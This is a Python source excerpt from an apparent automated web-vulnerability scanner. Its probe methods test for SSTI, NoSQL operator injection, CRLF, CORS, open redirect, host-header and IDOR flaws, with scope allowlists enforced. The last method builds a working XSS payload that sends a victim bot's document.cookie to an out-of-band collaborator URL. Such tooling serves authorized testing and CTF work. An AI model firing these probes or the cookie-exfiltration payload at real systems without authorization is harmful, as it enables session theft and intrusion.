            resp, denial = send(probe_scorer.OPEN_REDIRECT_MARKER, {}, allow_redirects=False)
            if denial is not None and "stderr" in denial:
                return denial
            if resp is not None:
                loc = resp.headers.get("Location", "")
                finding = probe_scorer.open_redirect_signal(resp.status_code, loc)
                stdout_lines.append(f"open_redirect: {resp.status_code} Location={loc!r} -> {'HIT' if finding else 'no'}")
                if finding:
                    findings.append(finding)

        if "cors" in checks:
            resp, denial = send(None, {"Origin": probe_scorer.CORS_ORIGIN}, allow_redirects=True)
            if denial is not None and "stderr" in denial:
                return denial
            if resp is not None:
                acao = resp.headers.get("Access-Control-Allow-Origin", "")
                acac = resp.headers.get("Access-Control-Allow-Credentials", "")
                finding = probe_scorer.cors_signal(probe_scorer.CORS_ORIGIN, acao, acac)
                stdout_lines.append(f"cors: ACAO={acao!r} ACAC={acac!r} -> {'HIT' if finding else 'no'}")
                if finding:
                    findings.append(finding)

        if "crlf" in checks and param:
            resp, denial = send(base_value + probe_scorer.CRLF_PAYLOAD_SUFFIX, {}, allow_redirects=False)
            if denial is not None and "stderr" in denial:
                return denial
            if resp is not None:
                finding = probe_scorer.crlf_signal(dict(resp.headers))
                stdout_lines.append(f"crlf: injected_header_present={'yes' if finding else 'no'}")
                if finding:
                    findings.append(finding)

        if "host_header" in checks:
            resp, denial = send(None, {"Host": probe_scorer.HOST_HEADER_MARKER}, allow_redirects=False)
            if denial is not None and "stderr" in denial:
                return denial
            if resp is not None:
                finding = probe_scorer.host_header_signal(self._response_text(resp), resp.headers.get("Location", ""))
                stdout_lines.append(f"host_header: reflected={'yes' if finding else 'no'}")
                if finding:
                    findings.append(finding)

        observations = self._diff_findings_to_observations(findings)
        return {
            "observations": observations,
            "stdout": "\n".join(stdout_lines),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
        }

    def _run_ssti_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        """Server-Side Template Injection probe: inject arithmetic in each common template
        syntax and confirm SSTI if the response contains the computed product (evaluated), not
        the raw expression (reflected). Unique operands keep it false-positive-free.

        params: ``param``, ``location`` (query|data), ``method``.
        """
        target = str(step.get("target", ""))
        timeout = int(step.get("timeout_sec", 60))
        method = str(request_cfg.get("method", "GET")).upper()
        param = str(request_cfg.get("param", "") or "")
        location = str(request_cfg.get("location", "query")).lower()
        url = self._build_url(target, request_cfg)
        allowlist = self._scope_allowlist(step)
        if not param:
            return {"observations": [], "stdout": "ssti probe skipped: no param", "stderr": "", "exit_code": 0, "runner": "builtin"}
        denial = self._scope_denial(url, allowlist)
        if denial is not None:
            return denial

        if location == "query":
            url = self._without_query_fields(url, {param})
        session = self._session(url)
        a, b = secrets.randbelow(9000) + 1000, secrets.randbelow(9000) + 1000
        try:
            max_payloads = max(1, min(int(request_cfg.get("max_payloads", 8) or 8), 8))
        except (TypeError, ValueError):
            max_payloads = 8
        findings: list[dict[str, Any]] = []
        proof: dict[str, Any] = {}
        stdout_lines = [f"ssti probe {url} param={param!r} operands={a}*{b}"]
        for payload, product in ssti_scorer.ssti_payloads(a, b)[:max_payloads]:
            params: dict[str, Any] = {}
            data: Any = None
            if location == "data":
                data = {param: payload}
            else:
                params = {param: payload}
            try:
                resp, denial = self._request_with_scope(
                    session, method=method, url=url, params=params, data=data, json_body=None,
                    headers={}, timeout=timeout, allow_redirects=True, allowlist=allowlist,
                )
            except (requests.Timeout, requests.RequestException):
                continue
            if denial is not None and "stderr" in denial:
                return denial
            if resp is None:
                continue
            finding = ssti_scorer.ssti_signal(self._response_text(resp), payload, product)
            if finding:
                findings.append(finding)
                proof = {"payload": payload, "computed_product": product, "status": resp.status_code}
                stdout_lines.append(f"ssti: {payload!r} evaluated -> {product}")
                break

        observations = self._diff_findings_to_observations(findings)
        return {
            "observations": observations,
            "stdout": "\n".join(stdout_lines),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
            "poc_evidence": proof,
        }

    def _run_nosqli_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        """Mongo-style operator-injection probe using a three-way boolean oracle.

        ``param=value`` and ``param[$eq]=value`` must behave alike, while
        ``param[$ne]=value`` must diverge. Query/form inputs use bracket notation; JSON inputs
        use a nested operator object. The runner never treats a two-response body difference
        alone as proof because that would flag endpoints which merely reflect parameter names.
        """
        target = str(step.get("target", ""))
        timeout = int(step.get("timeout_sec", 60))
        method = str(request_cfg.get("method", "GET")).upper()
        param = str(request_cfg.get("param", "") or "")
        location = str(request_cfg.get("location", "query")).lower()
        baseline_value = str(request_cfg.get("baseline_value", "1") or "1")
        url = self._build_url(target, request_cfg)
        allowlist = self._scope_allowlist(step)
        if not param:
            return {"observations": [], "stdout": "nosqli probe skipped: no param", "stderr": "", "exit_code": 0, "runner": "builtin"}
        denial = self._scope_denial(url, allowlist)
        if denial is not None:
            return denial

        # A caller may pass an endpoint that still contains the target field. Remove only
        # that field so operator requests do not contain both a literal and nested value.
        url = self._without_query_fields(url, {param, f"{param}[$eq]", f"{param}[$ne]"})
        session = self._session(url)

        def send(operator: str | None) -> tuple[ResponseSnapshot | None, dict | None]:
            params: dict[str, Any] = {}
            data: Any = None
            json_body: dict[str, Any] | None = None
            if location == "json":
                json_body = {param: {operator: baseline_value} if operator else baseline_value}
            else:
                key = f"{param}[{operator}]" if operator else param
                if location == "data":
                    data = {key: baseline_value}
                else:
                    params = {key: baseline_value}
            try:
                response, request_denial = self._request_with_scope(
                    session,
                    method=method,
                    url=url,
                    params=params,
                    data=data,
                    json_body=json_body,
                    headers={},
                    timeout=timeout,
                    allow_redirects=True,
                    allowlist=allowlist,
                )
            except (requests.Timeout, requests.RequestException):
                return None, None
            if request_denial is not None:
                return None, request_denial
            if response is None:
                return None, None
            return ResponseSnapshot(status=response.status_code, body=self._response_text(response), headers=dict(response.headers)), None

        snapshots: dict[str, ResponseSnapshot] = {}
        for label, operator in (("baseline", None), ("eq", "$eq"), ("ne", "$ne")):
            snapshot, request_denial = send(operator)
            if request_denial is not None and "stderr" in request_denial:
                return request_denial
            if snapshot is None:
                return {
                    "observations": [],
                    "stdout": f"nosqli probe {url} param={param!r}: {label} request failed",
                    "stderr": "NoSQLi oracle request failed",
                    "exit_code": 1,
                    "runner": "builtin",
                }
            snapshots[label] = snapshot

        finding = nosqli_scorer.nosqli_signal(
            snapshots["baseline"], snapshots["ne"], snapshots["eq"]
        )
        findings = [finding] if finding else []
        observations = self._diff_findings_to_observations(findings)
        statuses = "/".join(str(snapshots[label].status) for label in ("baseline", "eq", "ne"))
        return {
            "observations": observations,
            "stdout": f"nosqli probe {url} param={param!r} statuses baseline/eq/ne={statuses} -> {'HIT' if finding else 'no'}",
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
            "poc_evidence": {
                label: {
                    "status": snapshot.status,
                    "length": snapshot.length,
                    "body_sha256": hashlib.sha256(snapshot.body.encode("utf-8", errors="replace")).hexdigest(),
                }
                for label, snapshot in snapshots.items()
            },
        }

    _ID_PARAM_NAMES = {
        "id", "uid", "idx", "no", "num", "pid", "oid", "order", "orderid", "doc", "docid",
        "document", "documentid", "account", "accountid", "user", "userid", "file", "object",
    }

    def _has_id_param(self, url: str) -> bool:
        for key, _ in parse_qsl(urlparse(url).query, keep_blank_values=True):
            lowered = key.lower()
            if lowered in self._ID_PARAM_NAMES or lowered.endswith("_id") or lowered.endswith("id"):
                return True
        return False

    def _run_authz_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        """Access-control probe: replay the same request under each configured identity plus
        anonymous, and score the differential for broken access control / IDOR.

        Credentials come from ``self.identities`` (never from the step), so session tokens are
        not persisted. No-op when no identities are configured. params: ``method``, ``url``.
        """
        if not self.identities:
            return {"observations": [], "stdout": "authz probe skipped: no identities configured", "stderr": "", "exit_code": 0, "runner": "builtin"}

        target = str(step.get("target", ""))
        timeout = int(step.get("timeout_sec", 60))
        template_id = str(request_cfg.get("template_id", "") or "")
        if template_id:
            try:
                imported = self._materialize_request_template(template_id)
            except KeyError:
                return {"observations": [], "stdout": "", "stderr": "unknown imported request template", "exit_code": 2, "runner": "builtin"}
            method = str(imported["method"])
            url = str(imported["url"])
        else:
            method = str(request_cfg.get("method", "GET")).upper()
            url = self._build_url(target, request_cfg)
        allowlist = self._scope_allowlist(step)

        denial = self._scope_denial(url, allowlist)
        if denial is not None:
            return denial

        def replay(identity: Identity | None) -> ResponseSnapshot | None:
            session = requests.Session()
            headers: dict[str, str] = {}
            params: dict[str, Any] = {}
            data: Any = None
            json_body: Any = None
            request_method = method
            request_url = url
            if identity is not None:
                for cookie_name, cookie_value in identity.cookies.items():
                    session.cookies.set(cookie_name, cookie_value)
                headers = dict(identity.headers)
            try:
                if template_id:
                    refresh_denial = self._refresh_template_csrf(
                        template_id,
                        session=session,
                        timeout=timeout,
                        allowlist=allowlist,
                    )
                    if refresh_denial is not None:
                        return None
                    materialized = self._materialize_request_template(template_id)
                    request_method = str(materialized["method"])
                    request_url = str(materialized["url"])
                    params = self._normalize_mapping(materialized.get("params"))
                    data = self._normalize_body(materialized.get("data"))
                    json_body = materialized.get("json")
                    imported_headers = {
                        str(key): str(value)
                        for key, value in self._normalize_mapping(materialized.get("headers")).items()
                        if str(key).lower() not in {"authorization", "proxy-authorization", "cookie"}
                    }
                    headers = {**imported_headers, **headers}
                response, denied = self._request_with_scope(
                    session,
                    method=request_method,
                    url=request_url,
                    params=params,
                    data=data,
                    json_body=json_body,
                    headers=headers,
                    timeout=timeout,
                    allow_redirects=True,
                    allowlist=allowlist,
                )
            except (requests.Timeout, requests.RequestException):
                return None
            finally:
                session.close()
            if denied is not None or response is None:
                return None
            return ResponseSnapshot(status=response.status_code, body=self._response_text(response), headers=dict(response.headers))

        try:
            max_identities = max(1, min(int(request_cfg.get("max_identities", len(self.identities)) or 1), 2))
        except (TypeError, ValueError):
            max_identities = min(len(self.identities), 2)
        selected_identities = self.identities[:max_identities]
        responses: dict[str, ResponseSnapshot] = {}
        stdout_lines = [f"authz probe {url} identities={[i.name for i in selected_identities]}+anonymous"]
        for identity in selected_identities:
            snap = replay(identity)
            if snap is not None:
                responses[identity.name] = snap
                stdout_lines.append(f"{identity.name}: {snap.status} ({snap.length}b)")
        anon_snap = replay(None)
        if anon_snap is not None:
            responses[ANONYMOUS] = anon_snap
            stdout_lines.append(f"{ANONYMOUS}: {anon_snap.status} ({anon_snap.length}b)")

        point_name = str(request_cfg.get("param", "") or "").lower()
        has_id_param = self._has_id_param(url) or point_name in self._ID_PARAM_NAMES or point_name.endswith(("id", "_id"))
        if template_id and not has_id_param:
            template = self.request_templates.get(template_id, {})
            has_id_param = any(
                str(point.get("name", "")).lower() in self._ID_PARAM_NAMES
                or str(point.get("name", "")).lower().endswith(("id", "_id"))
                or str(point.get("location", "")) == "path"
                for point in template.get("injection_points", []) or []
                if isinstance(point, dict)
            )
        findings = authz_scorer.score_access(responses, has_id_param=has_id_param)
        stdout_lines.append(f"findings: {[f['vuln_class'] for f in findings]}")
        observations = self._diff_findings_to_observations(findings)
        return {
            "observations": observations,
            "stdout": "\n".join(stdout_lines),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
            "poc_evidence": {
                "identities": {
                    name: {
                        "status": snapshot.status,
                        "length": snapshot.length,
                        "body_sha256": hashlib.sha256(snapshot.body.encode("utf-8", errors="replace")).hexdigest(),
                        "canonical_sha256": canonical_body(
                            snapshot.body,
                            snapshot.headers.get("Content-Type", snapshot.headers.get("content-type", "")),
                        ).sha256,
                    }
                    for name, snapshot in responses.items()
                },
                "finding_classes": [finding["vuln_class"] for finding in findings],
                "structural_proofs": [finding["proof"] for finding in findings if isinstance(finding.get("proof"), dict)],
            },
        }

    def _run_xss_exfil_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        """Weaponize a confirmed XSS: submit a cookie-exfiltrating payload URL to a victim-bot
        endpoint and let the bot's browser beacon its secret cookie (often the flag) back to
        our OOB collaborator. SAGE only submits the request; the *bot* runs the JS.

        params: ``vuln_url`` (the XSS page), ``param`` (the XSS parameter), ``report_url``
        (bot-trigger endpoint), ``report_param`` (default ``url``), ``report_method``
        (default ``POST``). ``oob_base_url`` is injected per-step by the executor.
        """
        base_url = str(step.get("oob_base_url", "") or "").rstrip("/")
        if not base_url:
            return {"observations": [], "stdout": "xss_exfil skipped: no collaborator listener", "stderr": "", "exit_code": 0, "runner": "builtin"}

        vuln_url = str(request_cfg.get("vuln_url", "") or "")
        param = str(request_cfg.get("param", "") or "")
        report_url = str(request_cfg.get("report_url", "") or "")
        report_param = str(request_cfg.get("report_param", "url") or "url")
        report_method = str(request_cfg.get("report_method", "POST")).upper()
        timeout = int(step.get("timeout_sec", 60))
        allowlist = self._scope_allowlist(step)
        if vuln_url and param and not report_url and request_cfg.get("auto_discover_report_form"):
            known = [form for forms in self.known_forms.values() for form in forms]
            discovered = xss_chain.build_xss_exfil_params(vuln_url, param, known)
            if discovered:
                report_url = str(discovered["report_url"])
                report_param = str(discovered["report_param"])
                report_method = str(discovered["report_method"])
        if not (vuln_url and param and report_url):
            return {"observations": [], "stdout": "xss_exfil skipped: need vuln_url, param, report_url", "stderr": "", "exit_code": 0, "runner": "builtin"}

        denial = self._scope_denial(report_url, allowlist) or self._scope_denial(vuln_url, allowlist)
        if denial is not None:
            return denial

        token = secrets.token_hex(8)
        callback = f"{base_url}/exfil/{token}"
        # The exfil payload: on execution in the bot, beacon document.cookie to our listener.
        exfil_payload = f"<img src=x onerror=\"new Image().src='{callback}?c='+encodeURIComponent(document.cookie)\">"
        parsed = urlparse(vuln_url)
        query = [(k, v) for k, v in parse_qsl(parsed.query, keep_blank_values=True) if k != param]
        query.append((param, exfil_payload))
        malicious_url = urlunparse(parsed._replace(query=urlencode(query)))

        session = self._session(report_url)
        params: dict[str, Any] = {}
        data: Any = None
        if report_method == "GET":
            params = {report_param: malicious_url}
        else:
            data = {report_param: malicious_url}
        try:
            _, denial = self._request_with_scope(
                session, method=report_method, url=report_url, params=params, data=data,
                json_body=None, headers={}, timeout=timeout, allow_redirects=True, allowlist=allowlist,
            )
        except (requests.Timeout, requests.RequestException) as exc:
            return {"observations": [], "stdout": f"xss_exfil submit failed: {exc}", "stderr": str(exc), "exit_code": 1, "runner": "builtin"}
        if denial is not None and "stderr" in denial:
            return denial

        # Record the probe token; the orchestrator correlates the bot's callback (and extracts
        # the exfiltrated cookie/flag) at finalize.
        observation = {
            "type": "oob_probe",
            "value": f"xss_exfil:{param}",
            "token": token,
            "family": "xss_exfil",
            "param": param,
            "callback_url": callback,
        }
        return {
            "observations": [observation],
            "stdout": f"xss_exfil submitted to {report_url} ({report_param}) token={token} via {param}",
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
        }
